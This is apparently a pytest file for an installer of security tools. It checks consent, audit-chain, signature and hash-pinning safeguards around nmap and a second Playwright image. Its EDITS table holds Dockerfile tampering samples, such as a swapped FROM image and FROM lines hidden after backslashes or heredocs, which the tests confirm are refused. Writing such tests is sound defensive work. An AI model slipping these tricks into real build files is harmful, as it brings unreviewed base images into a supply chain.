    with open(supply.tools_chain(), "ab") as fh:
        fh.write(b"\xff\xfe not text\n")
    why = _refusal(repo, rows["nmap"])
    assert (why or "").startswith(f"{supply.UNTRUSTED}: "), why
    assert "cannot be checked against the tools chain" in why, why
    check = doctor.tools_installed(repo, daemons.lanes())
    assert check.status == doctor.FAIL, check
    assert "cannot be checked against the tools chain" in check.detail, check


@pytest.mark.parametrize("kind", [supply.INSTALLED, supply.INSTALL_FAILED])
def test_a_tools_chain_that_cannot_take_an_entry_never_stops_the_install_or_leaves_a_tool_live(repo, store,
                                                                                               monkeypatch, kind):
    # An AuditError from the tools chain used to end the whole install, and at the installed entry
    # it left a manifest row the chain did not hold. Chain before effect: a tool_installed entry the chain refuses
    # takes the record back and fails the tool at "chain"; a tool_install_failed entry it refuses is reported with the
    # failure. Either way the next tool is still tried, and nmap's rows and image are as they were.
    from knight import audit

    held, locked = _reinstall_nmap(repo)
    images_before = dict(store.images)
    before = len(install_entries())
    if kind == supply.INSTALL_FAILED:
        store.fail_build = "no network"
    real = supply._tools_append

    def refusing(entry_kind, data):
        if entry_kind == kind and data["tool"] == "nmap":
            raise audit.AuditError("the tools chain is locked by another process")
        return real(entry_kind, data)

    monkeypatch.setattr(supply, "_tools_append", refusing)
    found = install(repo)
    refused = found["nmap"]
    assert refused["status"] == "failed" and refused["not_installable"] is False, refused
    assert refused["stage"] == ("chain" if kind == supply.INSTALLED else "build"), refused
    assert "the tools chain is locked by another process" in refused["reason"], refused["reason"]
    _as_they_were(store, held, locked, images_before)
    # The chain holds no entry it refused, and a tool_installed entry it refused is followed by nmap's failure.
    taken = [(e["kind"], e["data"]["tool"]) for e in install_entries()[before:]]
    nmap_failed = [(supply.INSTALL_FAILED, "nmap")] if kind == supply.INSTALLED else []
    assert taken == nmap_failed + [(kind, t) for t in FOLDERS if t != "nmap"], taken
    others = {t: r["status"] for t, r in found.items() if t != "nmap"}
    assert others == dict.fromkeys(set(FOLDERS) - {"nmap"}, "failed" if kind == supply.INSTALL_FAILED else "installed")


@pytest.mark.parametrize("where", ["private_dir", "mkstemp", "replace", "gpgv"])
def test_an_os_error_while_nmap_is_kept_fails_it_at_fetch_and_the_install_goes_on(repo, store, monkeypatch, where):
    # An OSError in the verified fetch (the artifacts folder, the temp file a body is written to,
    # the rename that keeps an artifact, gpgv's own temp files) escaped as a traceback, with no tool_install_failed
    # entry, and the tools after nmap were never tried. It now fails nmap at "fetch", and the rest install. The
    # network is never reached: the signature and the body are stand-ins, and _verified does the rest.
    import errno
    import io
    import tempfile

    def broken(*args, **kwargs):
        raise OSError(errno.EIO, "Input/output error")

    def fetch(entry, row, *, today=None):
        if row.tool != "nmap":
            return keep()(entry, row, today=today)

        def prepare():
            folder = supply.artifact_path(entry["artifacts"][0]["sha256"]).parent
            paths.private_dir(folder)
            return folder

        target = {"private_dir": (paths, "private_dir"), "mkstemp": (tempfile, "mkstemp"),
                  "replace": (os, "replace"), "gpgv": (tempfile, "TemporaryDirectory")}[where]
        with monkeypatch.context() as m:
            m.setattr(supply, "gpgv_path", lambda: "/usr/bin/gpgv")
            m.setattr(supply, "_download_bytes", lambda *a, **k: b"a detached signature")
            m.setattr(supply, "_open", lambda *a, **k: io.BytesIO(BODY))
            if where != "gpgv":
                m.setattr(supply, "verify_openpgp", lambda signature, path, row: None)
            m.setattr(*target, broken)
            return supply._verified(entry["artifacts"], entry, row, prepare,
                                    lambda artifact: supply.artifact_path(artifact["sha256"]))

    monkeypatch.setattr(supply, "fetch", fetch)
    found = install(repo)
    refused = found["nmap"]
    assert (refused["status"], refused["stage"]) == ("failed", "fetch"), refused
    assert "Input/output error" in refused["reason"], refused["reason"]
    assert "nmap" not in supply.manifest() and "nmap" not in supply.machine_lock()
    assert [e["data"]["tool"] for e in install_entries() if e["kind"] == supply.INSTALL_FAILED] == ["nmap"]
    assert {t for t, r in found.items() if r["status"] == "installed"} == set(FOLDERS) - {"nmap"}


def test_a_symlinked_install_lock_refuses_the_install_without_a_traceback(repo, store, tmp_path):
    # os.open with O_NOFOLLOW raises ELOOP on a link planted as install.lock.
    folder = paths.private_dir(supply.machine_lock_path().parent)
    (folder / supply.INSTALL_LOCK).symlink_to(tmp_path / "elsewhere")
    with pytest.raises(supply.ConsentError, match="install lock"):
        supply.install(consent(repo), repo, docker=daemons.lanes())
    assert store.built() == [] and supply.manifest() == {}


def test_no_run_credential_an_earlier_test_made_reaches_this_module():
    # tests/test_credential.py and the run tests leave their credentials in credential._ISSUED
    # for the rest of the worker, and the autouse fixture keeps them out of every test here.
    assert credential.issued_here() == []


# --- The manifest row keeps what each release host's link agreed ----------

LINK = {"host": "nmap.org", "tls": {"version": "tls1.3", "group": "unknown", "key": "rsa"}}


def test_an_install_keeps_its_fetch_links_in_the_manifest_row_and_its_chain_entry(repo, store, monkeypatch):
    # Failing before R3: the manifest row had no place for them. A row with none (a tool built from its folder alone,
    # or a fetch that kept none) holds no links key, so the rows of every install before this read as they were.
    kept = keep()

    def fetch(entry, row, today=None):
        got = kept(entry, row, today=today)
        return supply.Fetched(got, links=(LINK,)) if row.tool == "nmap" else got

    monkeypatch.setattr(supply, "fetch", fetch)
    found = install(repo)
    assert found["nmap"]["status"] == "installed", found
    rows = supply.manifest()
    assert rows["nmap"].links == (LINK,) and rows["nmap"].as_dict()["links"] == [LINK]
    assert all("links" not in r.as_dict() for tool, r in rows.items() if tool != "nmap")
    nmap = [e for e in install_entries() if e["data"]["tool"] == "nmap"][-1]
    assert nmap["data"]["links"] == [LINK]


@pytest.mark.parametrize("links", [[], [{"host": "nmap.org"}], [{"host": "nmap.org", "tls": {"version": "tls1.4", "group": "unknown", "key": "rsa"}}],
                                   [{"host": "Not A Host", "tls": LINK["tls"]}], [{"host": "nmap.org", "tls": LINK["tls"], "x": 1}],
                                   [LINK] * 9, "nmap.org", None])
def test_a_manifest_row_whose_links_are_outside_the_words_is_refused(repo, store, links):
    found = install(repo)
    assert found["nmap"]["status"] == "installed", found
    path = supply.manifest_path()
    doc = json.loads(path.read_text())
    doc["nmap"]["links"] = links
    paths.replace_private(path, json.dumps(doc).encode())
    with pytest.raises(supply.ManifestError, match="links"):
        supply.manifest()
    doc["nmap"]["links"] = [LINK]
    paths.replace_private(path, json.dumps(doc).encode())
    assert supply.manifest()["nmap"].links == (LINK,)


def test_a_mixed_case_redirect_through_the_real_handler_still_installs(repo, store, monkeypatch, tmp_path):
    # A redirect to a mixed-case spelling of a row host passed _allowed, which compares the
    # lower-cased host, and then the link was kept under the mixed-case name, which the manifest refuses, so a verified
    # fetch failed the install at its record. The real tracked handler and the real fetch run here, through
    # _install_one; the signature check stands in, since this test is about the record.
    from test_supply_fetch import ReleaseHosts

    monkeypatch.setattr(supply, "fetch", lambda entry, row, *, today=None: (
        REAL_FETCH if row.tool == "nmap" else keep())(entry, row, today=today))
    monkeypatch.setattr(supply, "gpgv_path", lambda: "/bin/true")
    monkeypatch.setattr(supply, "verify_openpgp", lambda signature, path, row: None)
    routes = {"/dist/sigs/nmap-7.993.tar.bz2.asc": (200, {}, b"a signature"),
              "/dist/nmap-7.993.tar.bz2": (302, {"Location": "https://NMAP.Org/dist/real.tar.bz2"}, b""),
              "/dist/real.tar.bz2": (200, {}, BODY)}
    hosts = ReleaseHosts(tmp_path / "tls", monkeypatch, ("nmap.org",), routes)
    try:
        found = install(repo)
    finally:
        hosts.close()
    assert found["nmap"]["status"] == "installed", found["nmap"]
    (link,) = supply.manifest()["nmap"].links
    assert link["host"] == "nmap.org" and link["tls"]["version"] == "tls1.3"


def test_a_reinstall_of_the_same_image_keeps_its_build_time_and_takes_the_new_links(repo, store, monkeypatch):
    # The held row and the new one were compared links and all, so a reinstall whose links
    # differed (every first reinstall over an older row, which holds none) wrote the time of a build that did
    # not happen. Compared with the links left out, the held build time stays and the new links are taken.
    import time

    kept = keep()
    other = {"host": "nmap.org", "tls": {"version": "tls1.3", "group": "hybrid", "key": "rsa", "group_name": "X25519MLKEM768"}}
    links = [(LINK,)]

    def fetch(entry, row, today=None):
        got = kept(entry, row, today=today)
        return supply.Fetched(got, links=links[0]) if row.tool == "nmap" else got

    monkeypatch.setattr(supply, "fetch", fetch)
    assert install(repo)["nmap"]["status"] == "installed"
    first = supply.manifest()["nmap"]
    time.sleep(1.1)
    links[0] = (other,)
    assert install(repo)["nmap"]["status"] == "installed"
    second = supply.manifest()["nmap"]
    assert second.built == first.built and second.links == (other,)
    assert second.image_id == first.image_id


# --- a tool's second image: only while the operator's yes to the tool stands ----
# containers/browser-signin/ installs Playwright's packages and holds no tool.lock, so Knight built it as a folder of its own: for an
# operator who was never asked about Playwright, and for one who said no. Each refusal below built it before the change.

SECOND = "browser-signin"


def answer(repo: Path, yes: bool) -> dict:
    return supply.consent(at_terminal=True, confirm=lambda question: yes, accept_lock=None, show=lambda text: None, root=repo)


def second(repo: Path) -> str:
    return images.ready(SECOND, repo, daemon=daemons.lanes())


def refused_second(repo: Path, store, code: str) -> str:
    """The reason the second image is refused, with nothing asked of Docker and nothing built."""
    sent, built = len(store.sent), store.built()
    for call in (images.ready, images.ensure):
        with pytest.raises(images.NotInstalled) as found:
            call(SECOND, repo, daemon=daemons.lanes())
        assert str(found.value).startswith(f"{code}: build folder {SECOND}, playwright's second image, "), str(found.value)
    assert len(store.sent) == sent and store.built() == built
    return str(found.value)


def test_the_second_image_builds_once_the_operator_said_yes_and_playwright_is_installed(repo, store):
    install(repo)
    assert not [t for t in store.built() if t.startswith(f"knight-{SECOND}:")], "an install builds the tool's own image alone"
    wanted = f"knight-{SECOND}:{images.source_sha256(SECOND, repo)[:16]}"
    assert second(repo) == wanted and store.built()[-1] == wanted
    # A second call uses the image that is there, and a later yes for the same lock changes nothing.
    built = store.built()
    answer(repo, True)
    assert second(repo) == wanted and store.built() == built


def test_the_second_image_is_refused_to_an_operator_who_was_never_asked(repo, store):
    why = refused_second(repo, store, supply.NOT_INSTALLED)
    assert "holds no answer" in why and why.endswith("nothing was built or run, so run knight tools install")


def test_the_second_image_is_refused_to_an_operator_who_said_no(repo, store):
    answer(repo, False)
    assert "is a no (tool_declined)" in refused_second(repo, store, supply.NOT_INSTALLED)


def test_a_later_no_takes_the_yes_back_though_the_image_is_there(repo, store):
    install(repo)
    second(repo)
    answer(repo, False)
    assert "is a no (tool_declined)" in refused_second(repo, store, supply.NOT_INSTALLED)
    # And a new yes gives it back, with no new install: Playwright's own row still stands.
    answer(repo, True)
    second(repo)


def test_a_yes_alone_is_not_enough_when_playwrights_own_install_failed(repo, store, monkeypatch):
    # The install holds the lock to its folder's pins and to the cooldown; the second image has no such check of its own.
    monkeypatch.setattr(supply, "NO_IDENTITY_EXEMPT", supply.NO_IDENTITY_EXEMPT - {"playwright"})
    assert install(repo)["playwright"]["status"] == "failed"
    assert "is not installed from containers/browser/ as it stands" in refused_second(repo, store, supply.NOT_INSTALLED)


def test_a_yes_to_another_lock_of_playwright_does_not_cover_this_one(repo, store):
    install(repo)
    held = (repo / "containers/browser" / "tool.lock").read_bytes()
    edit_lock(repo, "browser", lambda entry: entry.update(released="2026-01-01"))
    answer(repo, True)
    (repo / "containers/browser" / "tool.lock").write_bytes(held)
    assert "covers another lock of playwright" in refused_second(repo, store, supply.NOT_INSTALLED)


def test_the_second_image_is_refused_once_playwrights_folder_moved_from_the_installed_one(repo, store):
    install(repo)
    path = repo / "containers/browser" / "browse.py"  # a file the comparison of the two folders does not read
    path.write_text(path.read_text() + "# moved\n")
    assert "is not installed from containers/browser/ as it stands" in refused_second(repo, store, supply.NOT_INSTALLED)


def edited(path: Path, change) -> None:
    before = path.read_bytes()
    path.write_bytes(change(before))
    assert path.read_bytes() != before, f"the edit changed nothing in {path}"


OTHER = b"mcr.microsoft.com/playwright/python:v1.64.0-noble@sha256:" + b"0" * 64
FROM = re.compile(rb"^FROM \S+$", re.MULTILINE)
READER = b"syntax=docker.io/other/reader:1\n"
# One edit of containers/browser-signin/ each, by name. Seven come first: Knight's reading of
# the Dockerfile let the marked ones build. Nothing reads the file now, so none of them is told from another.
EDITS = {
    "another_from": ("Dockerfile", lambda b: FROM.sub(b"FROM " + OTHER, b)),
    "syntax": ("Dockerfile", lambda b: b"# " + READER + b),
    "syntax_after_two_slashes": ("Dockerfile", lambda b: b"// " + READER + b),  # built
    "syntax_after_a_form_feed": ("Dockerfile", lambda b: b"#\x0c" + READER + b),  # built
    "from_after_two_backslashes": ("Dockerfile", lambda b: b + b"RUN true \\\\\nFROM " + OTHER + b"\n"),  # built
    "split_from_after_two_backslashes": ("Dockerfile", lambda b: b + b"RUN true \\\\\nFR\\\nOM " + OTHER + b"\n"),  # built
    "from_after_a_heredoc": ("Dockerfile", lambda b: b + b"RUN <<EOF\\\ntrue\nEOF\\\nFROM " + OTHER + b"\n"),  # built
    # Its first Low, and the pick beside it: an image a COPY or a mount names.
    "copy_from": ("Dockerfile", lambda b: b + b"COPY --from=" + OTHER + b" /x /x\n"),
    "mount_from": ("Dockerfile", lambda b: b + b"RUN --mount=type=bind,from=" + OTHER + b",target=/x true\n"),
    # What no reading of FROM lines would see, and what is no text at all.
    "another_playwright": ("requirements.txt", lambda b: re.sub(rb"^playwright==\S+", b"playwright==1.63.0", b, flags=re.MULTILINE)),
    "no_hash_check": ("Dockerfile", lambda b: b.replace(b" --require-hashes", b"")),
    "one_byte_of_the_script": ("workflow.py", lambda b: b + b"\n"),
    "a_comment": ("Dockerfile", lambda b: b + b"# a note\n"),
    "no_text": ("Dockerfile", lambda b: b + b"\xff\n"),
    "a_byte_order_mark": ("Dockerfile", lambda b: b"\xef\xbb\xbf" + b),
}


@pytest.mark.parametrize("name", EDITS)
def test_the_second_image_is_refused_once_a_byte_of_its_folder_moved(repo, store, name):
    """The folder is held by its own source hash, the one its image is tagged and bound by, in a file a
    person reviews. The yes to Playwright stands in each case."""
    file, change = EDITS[name]
    install(repo)
    path = layout.folder(SECOND, repo) / file
    held = path.read_bytes()
    edited(path, change)
    why = refused_second(repo, store, supply.NOT_INSTALLED)
    now = images.source_sha256(SECOND, repo)
    assert f"{SECOND}/ hashes to {now}, and config/supply/second-images.yaml holds " in why
    assert why.endswith("nothing was built or run, so restore the files from the repository")
    path.write_bytes(held)
    second(repo)


def test_a_file_added_to_the_second_folder_refuses_it_too(repo, store):
    install(repo)
    (layout.folder(SECOND, repo) / "more.py").write_text("")
    assert f"{SECOND}/ hashes to " in refused_second(repo, store, supply.NOT_INSTALLED)


PINNED = ("Dockerfile", "requirements.txt", "tool.lock")


@pytest.mark.parametrize("file", PINNED)
@pytest.mark.parametrize("how", ["moved", "missing", "link"])
def test_the_second_image_is_refused_once_a_file_that_pins_playwright_moved(repo, store, file, how):
    """containers/browser/'s base stands in its Dockerfile and its packages in requirements.txt and tool.lock. The second folder is as
    it was, and so is an image of it that is already there: the check is made at every use, not in a build alone."""
    install(repo)
    second(repo)
    path = repo / "containers/browser" / file
    if how == "moved" and file == "tool.lock":
        edit_lock(repo, "browser", lambda entry: entry.update(released="2026-01-01"))
    elif how == "moved":
        edited(path, lambda b: b + b"# moved\n")
    else:
        held = path.read_bytes()
        path.unlink()
        if how == "link":
            (repo / "elsewhere").write_bytes(held)
            path.symlink_to(repo / "elsewhere")
    sent, built = len(store.sent), store.built()
    with pytest.raises(images.ImageError) as found:
        second(repo)
    assert len(store.sent) == sent and store.built() == built
    if how == "moved" or (file == "requirements.txt" and how == "missing"):
        assert f"browser/{file} " in str(found.value) and "second-images.yaml" in str(found.value)


def test_a_lock_of_playwright_from_the_machine_lock_is_held_to_the_reviewed_one(repo, store, monkeypatch):
    """The yes covers the lock Knight builds from, which a machine lock's row replaces, so that one is compared."""
    install(repo)
    moved = supply.canonical_lock_bytes({**lock(repo, "browser"), "released": "2026-01-01"})
    monkeypatch.setattr(supply, "effective_lock", lambda folder, root=None: moved if folder == "browser" else None)
    why = refused_second(repo, store, supply.NOT_INSTALLED)
    assert "containers/browser/tool.lock is not the one the machine lock " in why
    # The files are right there and the machine lock is what differs, so the way out is its own.
    assert why.endswith("nothing was built or run, so remove its playwright row and run knight tools install")


def pins(repo: Path) -> Path:
    return repo / "config" / "supply" / "second-images.yaml"


def test_a_person_who_writes_the_new_hash_lets_the_changed_folder_build(repo, store):
    install(repo)
    edited(layout.folder(SECOND, repo) / "workflow.py", lambda b: b + b"# reviewed\n")
    old = supply.second_image_pins(repo)[SECOND]["source_sha256"]
    edited(pins(repo), lambda b: b.replace(old.encode(), images.source_sha256(SECOND, repo).encode()))
    assert second(repo).endswith(images.source_sha256(SECOND, repo)[:16])


NAMES, HOLDS, PINS = "images must name browser-signin, and nothing else", "must hold source_sha256, beside, which is browser, and pins", "pins must name Dockerfile, "
BROKEN = {
    "missing": (None, "cannot read "),
    "no_text": (lambda b: b"\xff", "cannot read "),
    "no_yaml": (lambda b: b"a: [\n", "cannot read "),
    "a_key_twice": (lambda b: re.sub(rb"(?m)^( +source_sha256: \S+\n)", rb"\1\1", b), "cannot read "),
    "a_list": (lambda b: b"[]\n", "must be a mapping of format, "),
    "empty": (lambda b: b"", "must be a mapping of format, "),
    "another_format": (lambda b: b.replace(b"second-images/1", b"second-images/2"), "must be a mapping of format, "),
    "one_more_key": (lambda b: b + b"more: 1\n", "must be a mapping of format, "),
    "no_rows": (lambda b: re.sub(rb"(?s)\nimages:.*", b"\nimages: 1\n", b), NAMES),
    "another_folder": (lambda b: b.replace(b"browser-signin:", b"zap-active:"), NAMES),
    "a_row_that_is_no_mapping": (lambda b: re.sub(rb"(?s)  browser-signin:.*", b"  browser-signin: 1\n", b), HOLDS),
    "beside_another_tool": (lambda b: b.replace(b"beside: browser\n", b"beside: zap\n"), HOLDS),
    "one_more_key_in_the_row": (lambda b: b.replace(b"    beside:", b"    more: 1\n    beside:"), HOLDS),
    "pins_that_are_no_mapping": (lambda b: re.sub(rb"(?s)    pins:.*", b"    pins: []\n", b), PINS),
    "another_pin": (lambda b: b.replace(b"      tool.lock:", b"      lock:"), PINS),
    "a_short_hash": (lambda b: re.sub(rb"(source_sha256: )\S+", rb"\1abc", b), "must be a SHA-256"),
    "a_pin_that_is_a_number": (lambda b: re.sub(rb"(requirements\.txt: )\S+", rb"\g<1>12", b), "must be a SHA-256"),
}


@pytest.mark.parametrize("name", BROKEN)
def test_a_reviewed_file_knight_cannot_read_refuses_the_second_image_and_no_other(repo, store, name):
    change, said = BROKEN[name]
    install(repo)
    if change is None:
        pins(repo).unlink()
    else:
        edited(pins(repo), change)
    why = refused_second(repo, store, supply.NOT_INSTALLED)
    assert "config/supply/second-images.yaml" in why and said in why
    assert images.second_refusal("guard", repo) is None


def test_a_reviewed_file_that_is_a_link_is_not_read(repo, store):
    install(repo)
    held = pins(repo).read_bytes()
    pins(repo).unlink()
    (repo / "elsewhere").write_bytes(held)
    pins(repo).symlink_to(repo / "elsewhere")
    assert "second-images.yaml" in refused_second(repo, store, supply.NOT_INSTALLED)


def test_the_hash_compared_is_the_one_the_image_is_built_from(repo, store, monkeypatch):
    """A folder that moves after ready() hashed it is not built: the hash held to the reviewed file is the one _build holds
    its private copy to, so no edit fits between the two."""
    install(repo)
    real = images.second_refusal

    # What the caller hashed is what is compared, not the folder as it stands when the gate is asked.
    assert f"{SECOND}/ hashes to {'0' * 64}, and " in str(real(SECOND, repo, "0" * 64)) and real(SECOND, repo) is None

    def moves(name, root=None, full=None):
        assert full == images.source_sha256(name, root), "ready() gives the gate the hash it tags and builds by"
        why = real(name, root, full)
        if name == SECOND:
            edited(layout.folder(SECOND, repo) / "Dockerfile", lambda b: FROM.sub(b"FROM " + OTHER, b))
        return why

    monkeypatch.setattr(images, "second_refusal", moves)
    built = store.built()
    with pytest.raises(images.SourceMoved):
        second(repo)
    assert store.built() == built


def test_a_difference_is_named_before_the_operators_answer_is_read(repo, store):
    # Never asked: a yes given now would be a yes to packages nobody compared with this folder, so the difference comes first.
    edited(layout.folder(SECOND, repo) / "requirements.txt", lambda b: b + b"# one more line\n")
    why = refused_second(repo, store, supply.NOT_INSTALLED)
    assert "second-images.yaml" in why and "holds no answer" not in why


def test_supplys_hash_of_a_folder_is_the_one_images_builds_and_binds(tmp_path, repo):
    """The checker cannot import knight.images, so supply hashes a plain folder itself (`folder_sha256`): the same number for
    every folder that takes nothing from elsewhere, and the same refusals."""
    held = [name for name in layout.holding(repo) if not images.stages(name)]
    assert SECOND in held and len(held) > 10
    for name in held:
        assert supply.folder_sha256(layout.folder(name, repo)) == images.source_sha256(name, repo), name
    odd = tmp_path / "odd"
    (odd / "a" / "b").mkdir(parents=True)
    for path, body in {"Dockerfile": b"FROM x\n", "a/b/c": b"", "a.b": b"1", "a/z": b"2"}.items():
        (odd / path).write_bytes(body)
    assert supply.folder_sha256(odd) == images._tree_sha256("odd", odd)
    for plant in (lambda: (odd / "__pycache__").mkdir(), lambda: (odd / ".dockerignore").write_text(""), lambda: (odd / "l").symlink_to("a.b")):
        plant()
        with pytest.raises(images.ImageError):
            images._tree_sha256("odd", odd)
        with pytest.raises(supply.SecondImageError):
            supply.folder_sha256(odd)
        for name in ("__pycache__", ".dockerignore", "l"):
            path = odd / name
            path.rmdir() if path.is_dir() else path.unlink(missing_ok=True)


@pytest.mark.parametrize("how", ["manifest", "chain", "record", "machine_lock"])
def test_supply_state_knight_cannot_trust_refuses_the_second_image_as_untrusted(repo, store, monkeypatch, how):
    install(repo)
    if how == "manifest":
        supply.manifest_path().chmod(0o644)
    elif how == "chain":
        with open(supply.tools_chain(), "a", encoding="utf-8") as chain:
            chain.write("{}\n")
    elif how == "record":
        monkeypatch.setattr(supply, "unheld", lambda: ["playwright"])
    else:
        supply.machine_lock_path().chmod(0o644)
        # The machine lock names what Playwright's own folder hashes to, so it is read, and refused, first.
        with pytest.raises(images.NotInstalled, match=rf"^{supply.UNTRUSTED}: the machine lock .* is not owner-only"):
            second(repo)
        return
    refused_second(repo, store, supply.UNTRUSTED)


def test_knight_tools_build_leaves_a_refused_second_image_out_and_builds_the_rest(repo, store, monkeypatch):
    from knight import tools

    monkeypatch.setattr(tools, "folders", lambda root=None: [SECOND, "guard"])
    [(folder, why)] = tools.refused(repo)
    assert folder == SECOND and why.startswith(f"{supply.NOT_INSTALLED}: ")
    assert [f for f, _ in tools.build(repo, daemon=daemons.lanes())] == ["guard"]
    install(repo)
    assert tools.refused(repo) == []
    assert [f for f, _ in tools.build(repo, daemon=daemons.lanes())] == [SECOND, "guard"]


@pytest.mark.parametrize("where", ["browser", SECOND])
def test_a_stray_folder_in_browser_leaves_the_second_image_out_and_not_every_image(repo, store, monkeypatch, where):
    """Md L1: a cached bytecode folder in containers/browser/ cannot be hashed, and knight tools build stopped on it
    before it built anything, the egress guard included."""
    from knight import tools

    monkeypatch.setattr(tools, "folders", lambda root=None: [SECOND, "guard"])
    install(repo)
    (layout.folder(where, repo) / "__pycache__").mkdir()
    [(folder, why)] = tools.refused(repo)
    assert folder == SECOND and f"build folder {where} " in why and "__pycache__" in why
    assert [f for f, _ in tools.build(repo, daemon=daemons.lanes())] == ["guard"]
    # A call is still refused, as before.
    with pytest.raises(images.ImageError, match="__pycache__"):
        second(repo)


def test_every_second_image_but_zap_actives_waits_for_the_tools_yes():
    """containers/zap-active/ is the one the owner let stand without the screen (docs/engineering/known-gaps.md). Any other extra build the catalog
    names must be in supply.SECOND_IMAGES, beside the folder whose lock the operator is asked about."""
    import yaml

    named = {extra: tool["wrapper"].rstrip("/") for tool in yaml.safe_load((images.repo_root() / "catalog" / "tools.yaml").read_text())
             ["catalog"]["tools"].values() for extra in tool.get("extra_builds", ())}
    assert named.pop("zap-active") == "zap" and named == supply.SECOND_IMAGES == {SECOND: "browser"}
    for name, first in supply.SECOND_IMAGES.items():
        assert images.third_party(first) and not images.third_party(name)
    assert images.second_refusal("zap-active") is None and images.second_refusal("guard") is None
